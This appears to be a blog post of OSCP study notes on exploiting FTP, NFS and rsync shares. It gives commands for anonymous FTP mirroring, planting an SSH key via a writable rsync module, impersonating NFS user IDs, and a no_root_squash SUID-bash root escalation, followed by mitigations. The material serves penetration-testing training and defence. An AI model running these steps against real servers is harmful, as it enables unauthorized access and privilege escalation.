---
lang: en
title: "FTP, NFS and rsync: reading, then writing"
date: 2026-12-27 12:00:00 +0100
categories: [OSCP Notes, Services]
tags: [oscp, ftp, nfs, rsync, linux]
description: "Three ways of sharing files, the same two questions, and why root on your machine can become root on the server."
---

## When to use this

When port 21, 873, 111 or 2049 is open. All three services often work without a password, because they were set up for a trusted network.

## Quick commands

FTP: check anonymous access and copy everything in one go.

```bash
nmap -p21 --script ftp-anon,ftp-syst 10.10.10.10
wget -m --no-passive ftp://anonymous:anonymous@10.10.10.10/
```

NFS: list the exports, mount one, look at the numeric identifiers.

```bash
showmount -e 10.10.10.10
sudo mount -t nfs -o vers=3,nolock 10.10.10.10:/srv/share /mnt/nfs
ls -lan /mnt/nfs
```

rsync: list the modules, then the content.

```bash
rsync rsync://10.10.10.10/
rsync --list-only rsync://10.10.10.10/backup/
rsync -av rsync://10.10.10.10/backup/ ./backup/
```

## How it works

Ask the same two questions every time: **what can I read, and where does what I write end up?**

| Writable place | What it allows |
|---|---|
| a web root | a page that runs code, see [file upload](/posts/file-upload-find-the-check-that-fails/) |
| a home directory | an SSH key in `.ssh/authorized_keys` |
| a folder of scripts run by a task | code run by the owner of the task |
| an ordinary folder | nothing by itself |

With a writable home directory in rsync:

```bash
rsync -av ./authorized_keys rsync://10.10.10.10/home_user/.ssh/
```

### NFS trusts the number, not the person

In its usual mode, NFS receives a user number from the client and believes it. If a file belongs to number 1005, create a user with this number on your machine:

```bash
sudo useradd -u 1005 nfsuser
sudo -u nfsuser ls -la /mnt/nfs/home
```

Only root is treated separately: by default the server turns it into an unprivileged user (`root_squash`). When an export has **`no_root_squash`**, this protection is gone. You need a shell on the server to use it. There, copy its own shell to the share:

```bash
cp /bin/bash /srv/share/bash
```

On your machine, as root, change its owner and set the SUID bit:

```bash
sudo chown root:root /mnt/nfs/bash
sudo chmod 4755 /mnt/nfs/bash
```

Then, on the server:

```bash
/srv/share/bash -p
```

Copying the server's binary, and not yours, avoids library errors. In `/etc/exports`, the option is visible to everyone.

## Common mistakes

- **Transferring in text mode over FTP.** Binaries arrive damaged. Type `binary` before `get`.
- **Forgetting `-p` with bash.** Without it, the shell drops the privileges.
- **A mount with `nosuid`.** If the share is itself mounted with this option on the server you are on, the SUID bit is ignored.
- **NFSv4 with names.** If every file belongs to `nobody`, mount in version 3.
- **An rsync module missing from the list.** It may be hidden, and still answer to its name.
- **Leaving the SUID shell behind.** Delete it as soon as you have your evidence.

## Detection and mitigation

- Disable anonymous FTP, or restrict it to reading in a separate folder. Prefer SFTP.
- In NFS, keep `root_squash`, name the authorized machines instead of `*`, mount with `nosuid`, and use Kerberos (`sec=krb5p`) for sensitive data.
- In rsync, set `auth users`, `read only = yes` and `hosts allow` for every module.
- Watch for changes to `authorized_keys`, and for new SUID files outside system folders.

## References

- [exports(5): NFS options](https://man7.org/linux/man-pages/man5/exports.5.html)
- [rsyncd.conf](https://download.samba.org/pub/rsync/rsyncd.conf.5)
- [MITRE ATT&CK T1039: Data from Network Shared Drive](https://attack.mitre.org/techniques/T1039/)
